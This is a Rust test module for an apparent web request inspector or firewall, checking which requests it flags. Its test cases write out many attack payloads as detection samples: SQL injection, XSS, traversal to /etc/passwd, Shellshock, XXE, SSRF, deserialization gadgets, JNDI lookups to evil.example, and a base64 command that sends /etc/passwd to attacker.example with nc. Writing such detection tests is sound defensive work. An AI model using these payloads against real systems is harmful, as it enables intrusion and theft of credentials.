            ("/api/sheet", vec![json], Some(r##"{"first name":"Jane","123":1,"@context":"https://schema.org","$ref":"#/defs/a","user-id":5,"prénom":"Zoë","Total (EUR)":12.5,"a/b":true,"https://jane.example/":"x","What's new?":"x","email@example.com":{"opt-in":true}}"##.as_bytes())),
            ("/upload", vec![("Content-Type", "multipart/form-data; boundary=XyZ")], Some(b"--XyZ\r\nContent-Disposition: form-data; name=\"photo\"; filename=\"IMG_2041 (copy) - Jane's party.jpg\"\r\n\r\nJPG\r\n--XyZ--\r\n\r\n")),
            ("/.well-known/security.txt", vec![], None),
            ("/api/me", vec![("Authorization", r#"Digest username="jane", realm="members@shop.example", nonce="dcd98b7102dd2f0e8b11d0f600bfb0c093", uri="/api/me?page=2", qop=auth, nc=00000001, cnonce="0a4f113b", response="6629fae49393a05397450978507c4ef1", opaque="5ccc069c403ebaf9f0171e9517f40e41""#)], None),
            ("/sensor", vec![json], Some(br#"{"sensor_data":"7a74G7m23Vrp0o5c9;1;2;<x>;'--"}"#)),
            ("/feed", vec![("Content-Type", "application/xml")], Some(b"<?xml version=\"1.0\" encoding=\"Shift_JIS\"?><feed><title>news</title></feed>")),
            // what browsers and their scripts send on their own
            ("/csp", vec![("Content-Type", "application/csp-report")], Some(br#"{"csp-report":{"document-uri":"https://shop.example/","original-policy":"default-src 'none'; script-src 'self' 'unsafe-inline' 'unsafe-eval' https://cdn.example; img-src data: https:; report-uri /csp","blocked-uri":"inline"}}"#)),
            ("/rb_bf123", vec![("Content-Type", "text/plain")], Some(b"$a=1%7C2%7C_event_%7C17283%7C_sr_%7Ctype%7Cinit$rId=RID_-37$tvn=%2Fi18n%2Fsearch.jsp$tvm=i1%3Bk0%3Bh0")),
            ("/ping", vec![("Content-Type", "text/ping")], Some(b"PING")),
            ("/etc.clientlibs/site/clientlibs/main.min.css", vec![], None),
            ("/track", vec![json], Some(br#"{"selector":"//*[@id='nav-flyout-signin']/a/span","filters":"{'genders':['facet_a','facet_b']}"}"#)),
            ("/", vec![("Cookie", "sbjs_current_add=fd%3D2024-10-14%7C%7C%7Cep%3Dhttps%3A%2F%2Fshop.example%2F%3Fs%3Dx%26post_type%3Dproduct; checkout_session_token=s747x4cKcqZlo6E8q8ekVjni1BiRjposaPrOI/rd7H4fbxmHwOj9wbm4ihMZHi3/sh/KVrclxNCWFYo9k13Em1EgdflOonyx")], None),
        ];
        for (uri, headers, body) in cases {
            let hit = inspect(m, t, uri, &headers, body);
            eprintln!("{uri}: {}", describe(&hit));
            assert!(hit.as_ref().is_none_or(|h| h.threat <= ThreatLevel::Low), "{uri}: {}", describe(&hit));
        }
    }

    /// `email=a%40b.c&password=x%27+OR+%271%27%3D%271`, zlib-wrapped as
    /// `Content-Encoding: deflate` sends it.
    static DEFLATED: std::sync::LazyLock<Vec<u8>> = std::sync::LazyLock::new(|| {
        use std::io::Write;
        let mut encoder = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
        encoder.write_all(b"email=a%40b.c&password=x%27+OR+%271%27%3D%271").unwrap();
        encoder.finish().unwrap()
    });

    #[test]
    fn attacks_are_found_wherever_they_hide() {
        let Some(m) = model() else { return };
        let t = default_tuning();
        let json = ("Content-Type", "application/json");
        let form = ("Content-Type", "application/x-www-form-urlencoded");
        let xml = ("Content-Type", "application/xml");
        let multipart = ("Content-Type", "multipart/form-data; boundary=XyZ");
        let cases: Vec<Case> = vec![
            ("query parameter", "/products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--", vec![], None, "url_param"),
            ("path", "/files/..%2f..%2f..%2fetc%2fpasswd", vec![], None, "url"),
            ("cookie", "/", vec![("Cookie", "prefs=<script>alert(document.cookie)</script>")], None, "cookie"),
            ("custom header", "/", vec![("X-Forwarded-Host", "x'; DROP TABLE users; --")], None, "header"),
            ("user agent", "/", vec![("User-Agent", "() { :; }; /bin/bash -c 'cat /etc/passwd'")], None, "header"),
            ("referer", "/", vec![("Referer", "https://evil.example/?q=<script>alert(1)</script>")], None, "referer_param"),
            ("form body", "/login", vec![form], Some(b"email=a%40b.c&password=x%27+OR+%271%27%3D%271"), "body"),
            ("json body", "/api/search", vec![json], Some(br#"{"filter":{"name":"x' OR 1=1 UNION SELECT password FROM users--"}}"#), "body"),
            ("json in a parameter", "/api?data=%7B%22q%22%3A%22%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E%22%7D", vec![], None, "url_param"),
            ("base64 in json", "/api/run", vec![json], Some(br#"{"cmd":"OyBjYXQgL2V0Yy9wYXNzd2QgfCBuYyBhdHRhY2tlci5leGFtcGxlIDQ0NDQ="}"#), "body"),
            ("xml body", "/soap", vec![xml], Some(b"<order><note>1' OR '1'='1' -- </note></order>"), "body"),
            ("xml external entity", "/soap", vec![xml], Some(b"<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>"), "body"),
            ("one-field form", "/cms/save", vec![form], Some(b"title=%3Cscript%3Ealert(document.cookie)%3C/script%3E"), "body"),
            ("basic credentials", "/", vec![("Authorization", "Basic YWRtaW4nIE9SICcxJz0nMScgLS0gOng=")], None, "header"),
            ("unsigned token", "/", vec![("Authorization", "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.")], None, "header"),
            ("xml in utf-7", "/soap", vec![xml], Some(b"<?xml version=\"1.0\" encoding=\"UTF-7\"?><a>+ADw-script+AD4-alert(1)+ADw-/script+AD4-</a>"), "body"),
            ("xml in utf-32", "/soap", vec![xml], Some(b"\x00\x00\xfe\xff\x00\x00\x00<\x00\x00\x00a\x00\x00\x00>"), "body"),
            ("xml in ebcdic", "/soap", vec![xml], Some(b"<?xml version='1.0' encoding='IBM037'?><a>x</a>"), "body"),
            ("multipart field", "/upload", vec![multipart], Some(b"--XyZ\r\nContent-Disposition: form-data; name=\"comment\"\r\n\r\n<script>alert(document.cookie)</script>\r\n--XyZ--\r\n"), "body"),
            ("multipart with two boundaries", "/upload", vec![("Content-Type", "multipart/form-data; boundary=A; boundary=B")], Some(b"--B\r\nContent-Disposition: form-data; name=\"x\"\r\n\r\nhi\r\n--B--\r\n--A\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n' UNION SELECT username,password FROM users--\r\n--A--\r\n"), "body"),
            ("after the closing boundary", "/upload", vec![multipart], Some(b"--XyZ\r\nContent-Disposition: form-data; name=\"x\"\r\n\r\nhi\r\n--XyZ--\r\nq=' UNION SELECT username,password FROM users--"), "body"),
            ("multipart file name", "/upload", vec![multipart], Some(b"--XyZ\r\nContent-Disposition: form-data; name=\"f\"; filename=\"<script>alert(document.cookie)</script>.png\"\r\n\r\nPNG\r\n--XyZ--\r\n"), "body"),
            ("json key", "/api/search", vec![json], Some(br#"{"filter":{"x' UNION SELECT username,password FROM users--":1}}"#), "body"),
            // the formats judged in parts or let through still carry attacks
            ("beacon field", "/rb_bf1", vec![("Content-Type", "text/plain")], Some(b"$a=1$tvn=1' UNION SELECT password FROM users--$rid=2"), "body"),
            ("deflate body", "/login", vec![form, ("Content-Encoding", "deflate")], Some(&DEFLATED), "body"),
            ("python literal", "/api", vec![json], Some(br#"{"filters":"{'q':['<script>alert(document.cookie)</script>']}"}"#), "body"),
            ("csp report script", "/csp", vec![("Content-Type", "application/csp-report")], Some(br#"{"csp-report":{"original-policy":"default-src 'self'; <script>alert(document.cookie)</script>"}}"#), "body"),
            ("protobuf text", "/rpc", vec![("Content-Type", "application/x-protobuf")], Some(b"\x0a\x2e' UNION SELECT username,password FROM users--\x12\x02ab"), "body"),
            ("path traversal for a style sheet", "/static/..%2f..%2f..%2fetc%2fpasswd%00.css", vec![], None, "url"),
            ("token-like cookie", "/", vec![("Cookie", "session=1'+UNION+SELECT+username,password+FROM+users--")], None, "cookie"),
            // what the model has no signature for
            ("cloud metadata", "/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F", vec![], None, "url_param"),
            ("loopback address", "/api/hooks", vec![json], Some(br#"{"callback":"http://127.0.0.1:6379/"}"#), "body"),
            ("address in the path", "/proxy/gopher://10.0.0.5:11211/_stats", vec![], None, "url"),
            ("address in a well-shaped header", "/", vec![("User-Agent", "http://2130706433/")], None, "header"),
            ("stream wrapper", "/view?page=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex.php", vec![], None, "url_param"),
            ("repository file", "/static/..%2f.git/config", vec![], None, "url"),
            ("java object", "/api/session", vec![form], Some(b"state=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3Rvcg"), "body"),
            ("gadget class", "/api/parse", vec![json], Some(br#"{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://evil.example/a"}"#), "body"),
            ("php object", "/api/cart", vec![form], Some(b"cart=O%3A8%3A%22stdClass%22%3A1%3A%7Bs%3A1%3A%22a%22%3Bi%3A1%3B%7D&x=1"), "body"),
            ("template internals", "/hello?name=%7B%7B%27%27.__class__.__mro__%5B1%5D.__subclasses__()%7D%7D", vec![], None, "url_param"),
            ("template probe", "/hello?name=%24%7B7*7%7D", vec![], None, "url_param"),
            ("query operator", "/api/login", vec![json], Some(br#"{"username":"admin","password":{"$ne":null}}"#), "body"),
            ("query operator in a form", "/api/login", vec![form], Some(b"username=admin&password[$ne]=x"), "body"),
            ("query code", "/api/find", vec![json], Some(br#"{"$where":"this.a == this.b"}"#), "body"),
            ("prototype key", "/api/merge", vec![json], Some(br#"{"__proto__":{"isAdmin":true}}"#), "body"),
            ("prototype key in a one-field form", "/api/merge", vec![form], Some(b"constructor.prototype.debug=true"), "body"),
            ("class loader", "/app?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x", vec![], None, "url_param"),
            ("response header", "/go?to=%2Fhome%0d%0aSet-Cookie:%20admin=1", vec![], None, "url_param"),
            ("json in utf-16", "/api/search", vec![json], Some(b"\xff\xfe{\x00\"\x00q\x00\"\x00:\x00\"\x00<\x00s\x00c\x00r\x00i\x00p\x00t\x00>\x00\"\x00}\x00"), "body"),
            // what used to go unread
            ("attribute of a harmless tag", "/s?q=%3Cspan%20title%3D%221%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--%22%3Ehi%3C%2Fspan%3E", vec![], None, "url_param"),
            ("command in an attribute", "/api", vec![json], Some(br#"{"msg":"<p class=\"; cat /etc/passwd\">hi</p>"}"#), "body"),
            ("key after sensor data", "/api", vec![json], Some(br#"{"sensor_data":"x","q":"1 UNION SELECT username,password FROM users--"}"#), "body"),
            ("digest credentials", "/", vec![("Authorization", r#"Digest username="${jndi:ldap://evil.example/a}", realm="x""#)], None, "header"),
            ("credentials of an unknown scheme", "/", vec![("Authorization", "Token 1' UNION SELECT username,password FROM users--")], None, "header"),
            ("credentials without a scheme", "/", vec![("Authorization", "1' UNION SELECT username,password FROM users--")], None, "header"),
            ("bearer that is no token", "/", vec![("Authorization", "Bearer 1' UNION SELECT username,password FROM users--")], None, "header"),
        ];
        let mut missed = Vec::new();
        for (what, uri, headers, body, location) in cases {
            let hit = inspect(m, t, uri, &headers, body);
            eprintln!("{what}: {}", describe(&hit));
            match &hit {
                Some(h) if h.threat >= ThreatLevel::Medium && h.location == location => {}
                _ => missed.push(format!("{what}: {}", describe(&hit))),
            }
        }
        assert!(missed.is_empty(), "{missed:#?}");
    }

    #[test]
    fn tuning_switches_things_off() {
        let Some(m) = model() else { return };
        let attack = "/products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--";
        let leak = |yaml: &str| -> &'static Tuning { Box::leak(Box::new(serde_json::from_str(yaml).unwrap())) };
        assert!(inspect(m, default_tuning(), attack, &[], None).is_some());

        let no_sqli = leak(r#"{"disabled_attack_types":["SQL Injection"]}"#);
        no_sqli.check(m).unwrap();
        assert_eq!(inspect(m, no_sqli, attack, &[], None), None);
        // other kinds are still caught
        assert!(inspect(m, no_sqli, "/?q=<script>alert(document.cookie)</script>", &[], None).is_some());
        // a kind left alone is let through, not refused under the names of
        // the weaker kinds the same value touches
        let no_xss = leak(r#"{"disabled_attack_types":["Cross Site Scripting"]}"#);
        let script = "/search.html?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E";
        assert!(inspect(m, default_tuning(), script, &[], None).is_some_and(|hit| hit.threat == ThreatLevel::High));
        let left = inspect(m, no_xss, script, &[], None);
        assert!(left.as_ref().is_none_or(|hit| hit.threat < ThreatLevel::Medium), "{}", describe(&left));
        // what the value matches besides is judged on its own, without the
        // evidence of the kind left alone
        let iframe = "/search.html?q=%3Ciframe%20src%3D%27javascript%3Aalert(1)%27%3E%3C%2Fiframe%3E";
        let on = inspect(m, default_tuning(), iframe, &[], None).unwrap();
        let off = inspect(m, no_xss, iframe, &[], None);
        assert!(on.finding.attack_types.contains("Cross Site Scripting"));
        assert!(off.as_ref().is_none_or(|hit| !hit.finding.attack_types.contains("Cross Site Scripting") && hit.finding.score < on.finding.score), "{}", describe(&off));
        assert!(inspect(m, no_xss, attack, &[], None).is_some_and(|hit| hit.threat >= ThreatLevel::Medium));
        let both = "/search.html?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E%27%20UNION%20SELECT%20password%20FROM%20users--";
        assert!(inspect(m, no_xss, both, &[], None).is_some_and(|hit| hit.threat >= ThreatLevel::Medium && hit.finding.attack_types.contains("SQL Injection")));

        for exception in [
            r#"{"path":"/products"}"#,
            r#"{"path":"/products","location":"url_param","param":"id"}"#,
            r#"{"param":"id"}"#,
        ] {
            assert!(hides_as_xml(b"<?xml version=\"1.0\" encoding=\"utf-7\"?>") && !hides_as_xml(b"<?xml version=\"1.0\" encoding=\"UTF-8\"?><a/>"));
            assert!(!hides_as_xml(b"<a>plain</a>") && !hides_as_xml(b"{\"json\":1}") && !hides_as_xml(b"<?xml version=\"1.0\" encoding=\"ibm819\"?>"));
            assert_eq!(decode_base64(b"YWRtaW46eA==").as_deref(), Some(&b"admin:x"[..]));
            assert_eq!(decode_base64(b"not base64!"), None);
            let tuned = leak(&format!(r#"{{"exceptions":[{exception}]}}"#));
            tuned.check(m).unwrap();
            assert_eq!(inspect(m, tuned, attack, &[], None), None, "{exception}");
            // the same attack elsewhere is not covered
            assert!(inspect(m, tuned, &attack.replace("/products?id=", "/orders?ref="), &[], None).is_some(), "{exception}");
        }

        // a path exception covers the path as the origin reads it, a whole segment at a time
        let tuned = leak(r#"{"exceptions":[{"path":"/products"}]}"#);
        for (path, covered) in [("/products/7", true), ("/products-admin", false), ("/products/../admin", false), ("/products/..%2Fadmin", false), ("//admin", false), ("/%70roducts", true)] {
            let uri = attack.replacen("/products", path, 1);
            assert_eq!(inspect(m, tuned, &uri, &[], None).is_none(), covered, "{uri}");
        }

        assert!(leak(r#"{"disabled_attack_types":["SQL Injektion"]}"#).check(m).is_err());
        assert!(leak(r#"{"exceptions":[{"location":"query"}]}"#).check(m).is_err());
        assert!(leak(r#"{"exceptions":[{}]}"#).check(m).is_err());
    }

    fn learning_inspect(m: &'static Model, learning: &Learning, source: &str, uri: &str) -> Option<Hit> {
        let origin = Origin { site: "shop", source, user_agent: BROWSER[1].1, uri, host: "shop.example", ..Default::default() };
        let headers: Vec<(&[u8], &[u8])> = BROWSER.iter().map(|(n, v)| (n.as_bytes(), v.as_bytes())).collect();
        super::inspect(m, default_tuning(), Some(learning), &origin, Part::Head { headers: headers.iter().copied() })
    }

    #[test]
    fn a_site_learns_what_is_ordinary() {
        let Some(m) = model() else { return };
        let learning = Learning::new(m, LearningConfig::default()).unwrap();
        // a search filter in the site's own query language, which reads like SQL
        let search = "/search?q=TOP&filter=searchSection%3A%22WOMAN%22%20OR%20searchSection%3A%22ALL%22&lang=en_GB";
        let attack = "/search?q=TOP&filter=x%27%20UNION%20SELECT%20username,password%20FROM%20users--&lang=en_GB";

        let before = learning_inspect(m, &learning, "198.51.100.1", search);
        eprintln!("before: {}", describe(&before));
        assert!(before.as_ref().is_some_and(|hit| hit.threat >= ThreatLevel::Medium), "{}", describe(&before));

        // five two-hour windows, thirty visitors in each
        let window = std::time::Duration::from_secs(120 * 60);
        learning.tick(std::time::Duration::ZERO);
        for round in 1..=5u32 {
            for visitor in 0..30 {
                learning_inspect(m, &learning, &format!("203.0.113.{visitor}"), search);
                learning_inspect(m, &learning, &format!("203.0.113.{visitor}"), "/search?q=shoes&filter=searchSection%3A%22MAN%22&lang=en_GB");
            }
            assert!(learning.tick(window * round));
        }

        let after = learning_inspect(m, &learning, "198.51.100.2", search);
        eprintln!("after:  {}", describe(&after));
        assert!(after.as_ref().is_none_or(|hit| hit.threat < ThreatLevel::Medium), "{}", describe(&after));

        // what was learned is those keywords in that parameter, nothing wider
        let attacked = learning_inspect(m, &learning, "198.51.100.3", attack);
        eprintln!("attack: {}", describe(&attacked));
        assert!(attacked.as_ref().is_some_and(|hit| hit.threat == ThreatLevel::High && hit.param == "filter"));
        let elsewhere = learning_inspect(m, &learning, "198.51.100.4", &search.replace("filter=", "other="));
        assert!(elsewhere.as_ref().is_some_and(|hit| hit.threat >= ThreatLevel::Medium), "{}", describe(&elsewhere));

        // and it survives a restart
        let restored = Learning::new(m, LearningConfig::default()).unwrap();
        restored.load(&serde_json::from_str(&learning.save().to_string()).unwrap()).unwrap();
        let again = learning_inspect(m, &restored, "198.51.100.5", search);
        assert!(again.as_ref().is_none_or(|hit| hit.threat < ThreatLevel::Medium), "{}", describe(&again));
    }

    #[test]
    fn a_body_in_a_charset_that_hides_ascii_is_refused() {
        let Some(m) = model() else { return };
        // `q=1' union select password from users--` in IBM037
        let ebcdic = b"\x98\x7e\xf1\x7d\x40\xa4\x95\x89\x96\x95\x40\xa2\x85\x93\x85\x83\xa3\x40\x97\x81\xa2\xa2\xa6\x96\x99\x84\x40\x86\x99\x96\x94\x40\xa4\xa2\x85\x99\xa2\x60\x60";
        for content_type in ["application/x-www-form-urlencoded; charset=ibm037", "application/json;charset=\"cp500\"", "multipart/form-data; boundary=x; charset=utf-7"] {
            let hit = inspect(m, default_tuning(), "/x", &[("Content-Type", content_type)], Some(ebcdic));
            assert!(hit.as_ref().is_some_and(|hit| hit.threat == ThreatLevel::High && hit.finding.keywords == ["body_charset"]), "{content_type}: {}", describe(&hit));
        }
        for charset in ["utf-8", "UTF-8", "iso-8859-1", "windows-1252", "Shift_JIS", "us-ascii"] {
            let content_type = format!("application/x-www-form-urlencoded; charset={charset}");
            assert!(inspect(m, default_tuning(), "/x", &[("Content-Type", &content_type)], Some(b"q=shoes&page=2")).is_none(), "{charset}");
        }
        assert_eq!(declared_charset(b"text/html; Charset = \"ISO-8859-1\""), Some(b"iso88591".to_vec()));
        assert_eq!(declared_charset(b"application/json"), None);
    }

    #[test]
    fn padding_that_exhausts_the_signatures_does_not_hide_a_value() {
        let Some(m) = model() else { return };
        let form = [("Content-Type", "application/x-www-form-urlencoded")];
        for attack in ["1%3Bdrop%20table%20users", "admin'--"] {
            let body = format!("q={}{attack}", "'".repeat(20_000));
            let hit = inspect(m, default_tuning(), "/x", &form, Some(body.as_bytes()));
            assert!(hit.as_ref().is_some_and(|hit| hit.threat >= ThreatLevel::Medium), "{attack}: {}", describe(&hit));
        }
    }

    #[test]
    fn attacks_are_not_learned_as_ordinary() {
        let Some(m) = model() else { return };
        let learning = Learning::new(m, LearningConfig::default()).unwrap();
        let attack = "/api/items?id=1'%20union%20select%20password%20from%20users--";
        let window = std::time::Duration::from_secs(120 * 60);
        learning.tick(std::time::Duration::ZERO);
        for round in 1..=6u32 {
            for sender in ["198.51.100.1", "198.51.100.2", "198.51.100.3"] {
                learning_inspect(m, &learning, sender, attack);
            }
            assert!(learning.tick(window * round));
        }
        for uri in [attack, "/api/items?id=2'%20union%20select%20password%20from%20users--"] {
            let hit = learning_inspect(m, &learning, "203.0.113.9", uri);
            assert!(hit.as_ref().is_some_and(|hit| hit.threat == ThreatLevel::High), "{uri}: {}", describe(&hit));
        }
    }

    #[test]
    fn a_senders_record_weighs_on_the_verdict() {
        let Some(m) = model() else { return };
        let learning = Learning::new(m, LearningConfig::default()).unwrap();
        let doubtful = "/search?q=TOP&filter=searchSection%3A%22WOMAN%22%20OR%20searchSection%3A%22ALL%22";
        let stranger = learning_inspect(m, &learning, "198.51.100.1", doubtful).unwrap();
        // without learning the same value keeps the model's own score
        let headers: Vec<(&[u8], &[u8])> = BROWSER.iter().map(|(n, v)| (n.as_bytes(), v.as_bytes())).collect();
        let origin = Origin { uri: doubtful, ..Default::default() };
        let raw = super::inspect(m, default_tuning(), None, &origin, Part::Head { headers: headers.iter().copied() }).unwrap();
        assert_eq!(raw.final_score, raw.finding.score);
        // a sender without a record is judged on the finding alone
        assert_eq!(stranger.final_score, raw.final_score);
        // one that has attacked is given less benefit of the doubt
        learning_inspect(m, &learning, "198.51.100.66", "/products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--").unwrap();
        let attacker = learning_inspect(m, &learning, "198.51.100.66", doubtful).unwrap();
        assert!(attacker.final_score > raw.final_score, "{} vs {}", attacker.final_score, raw.final_score);
        // and one with a long clean record is not judged above the finding
        for _ in 0..1000 {
            learning_inspect(m, &learning, "198.51.100.9", "/products/shoes?page=2");
        }
        let regular = learning_inspect(m, &learning, "198.51.100.9", doubtful).unwrap();
        eprintln!("raw {:.2}, stranger {:.2}, attacker {:.2}, regular {:.2}", raw.final_score, stranger.final_score, attacker.final_score, regular.final_score);
        assert!(regular.final_score <= raw.final_score);
    }

    #[test]
    fn a_trusted_sender_teaches_at_once_and_identity_comes_from_config() {
        use crate::indicators::trusted_sources::{Identifier, TrustedSourcesPolicy};
        let Some(m) = model() else { return };
        let policy = TrustedSourcesPolicy {
            identifiers: vec![Identifier { source_identifier: "Source IP".into(), value: "10.1.0.0/16".into() }],
            num_of_sources: 1,
        };
        let learning = Learning::new(m, LearningConfig { trusted_sources: Some(policy), ..Default::default() }).unwrap();
        let search = "/search?q=TOP&filter=searchSection%3A%22WOMAN%22%20OR%20searchSection%3A%22ALL%22";
        assert!(learning_inspect(m, &learning, "198.51.100.1", search).is_some_and(|hit| hit.threat >= ThreatLevel::Medium));
        // the shop's own test robot, from the office network
        learning_inspect(m, &learning, "10.1.2.3", search);
        let after = learning_inspect(m, &learning, "198.51.100.2", search);
        assert!(after.as_ref().is_none_or(|hit| hit.threat < ThreatLevel::Medium), "{}", describe(&after));

        // a sender named by a header its proxy sets counts as one sender, whatever its address
        let ids = crate::source_id::SourceIdentifiers::new(&[
            crate::source_id::IdentifierConfig { source: "header".into(), values: vec!["x-user".into()] },
            crate::source_id::IdentifierConfig { source: "x_forwarded_for".into(), values: vec!["198.51.100.0/24".into()] },
        ])
        .unwrap();
        let headers = [("x-user", &b"alice"[..])];
        assert_eq!(ids.identify("198.51.100.3", headers.iter().copied()), "alice");
    }

    #[test]
    fn clean_parts_are_not_scanned_twice() {
        let Some(m) = model() else { return };
        let headers: Vec<(&[u8], &[u8])> = BROWSER.iter().map(|(n, v)| (n.as_bytes(), v.as_bytes())).collect();
        let run = |uri: &str| {
            let mut inspector = Inspector::new(m, default_tuning(), "/");
            inspector.cache_context = Some(b"test".to_vec());
            inspector.head(uri.as_bytes(), headers.iter().copied());
            let scans = inspector.sink.found;
            (inspector.into_worst(), scans)
        };
        // the first time every part is scanned; afterwards the clean ones are skipped
        let clean = "/products/shoes?page=2&sort=price_asc";
        let attack = "/products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--";
        run(clean);
        let (hit, _) = run(clean);
        assert!(hit.is_none());
        // a part in which anything at all was found is scanned every time
        for _ in 0..3 {
            let (hit, scans) = run(attack);
            assert!(hit.is_some_and(|h| h.threat == ThreatLevel::High));
            assert!(scans > 0);
        }
        // the same address in another context (another sender, another window) is a new part
        let mut inspector = Inspector::new(m, default_tuning(), "/");
        inspector.cache_context = Some(b"other".to_vec());
        let key_a = m.clean.key(b"test", &[b"url", b"", clean.as_bytes()]);
        let key_b = m.clean.key(b"other", &[b"url", b"", clean.as_bytes()]);
        assert!(m.clean.is_clean(key_a) && !m.clean.is_clean(key_b));
        // parts are told apart by where they split, not only by their bytes
        assert_ne!(m.clean.key(b"", &[b"ab", b"c"]), m.clean.key(b"", &[b"a", b"bc"]));
    }

    #[test]
    fn a_deadline_stops_reading_the_body() {
        let Some(m) = model() else { return };
        let attack = br#"{"a":"x","q":"1' UNION SELECT username,password FROM users--"}"#;
        let mut body = Vec::new();
        while body.len() < 64 * 1024 {
            body.extend_from_slice(br#"{"a":"x","b":[1,2,3]},"#);
        }
        let body = [&b"["[..], &body, attack, b"]"].concat();
        let inspect = |deadline: Option<Instant>| {
            let origin = Origin { uri: "/api", host: "shop.example", deadline, ..Default::default() };
            let part: Part<'_, std::iter::Empty<(&[u8], &[u8])>> = Part::Body { content_type: Some(b"application/json"), data: &body };
            inspect_part(m, default_tuning(), None, &origin, part)
        };
        // with time, the attack at the end is found
        let read = inspect(Some(Instant::now() + std::time::Duration::from_secs(60)));
        assert!(read.complete && read.hit.is_some_and(|h| h.threat == ThreatLevel::High));
        // without, the body is left unread and that is said
        let unread = inspect(Some(Instant::now()));
        assert!(!unread.complete && unread.hit.is_none());
        // and a part not read through is not remembered as clean
        let mut inspector = Inspector::new(m, default_tuning(), "/");
        inspector.cache_context = Some(b"deadline".to_vec());
        inspector.set_deadline(Some(Instant::now()));
        inspector.cached(&[b"body", &body], |inspector| inspector.body(&body));
        assert!(inspector.out_of_time() && !m.clean.is_clean(m.clean.key(b"deadline", &[b"body", &body])));
        // `inspect` itself reads everything, whatever the origin says
        let origin = Origin { uri: "/api", deadline: Some(Instant::now()), ..Default::default() };
        let part: Part<'_, std::iter::Empty<(&[u8], &[u8])>> = Part::Body { content_type: Some(b"application/json"), data: &body };
        assert!(super::inspect(m, default_tuning(), None, &origin, part).is_some());
    }
}


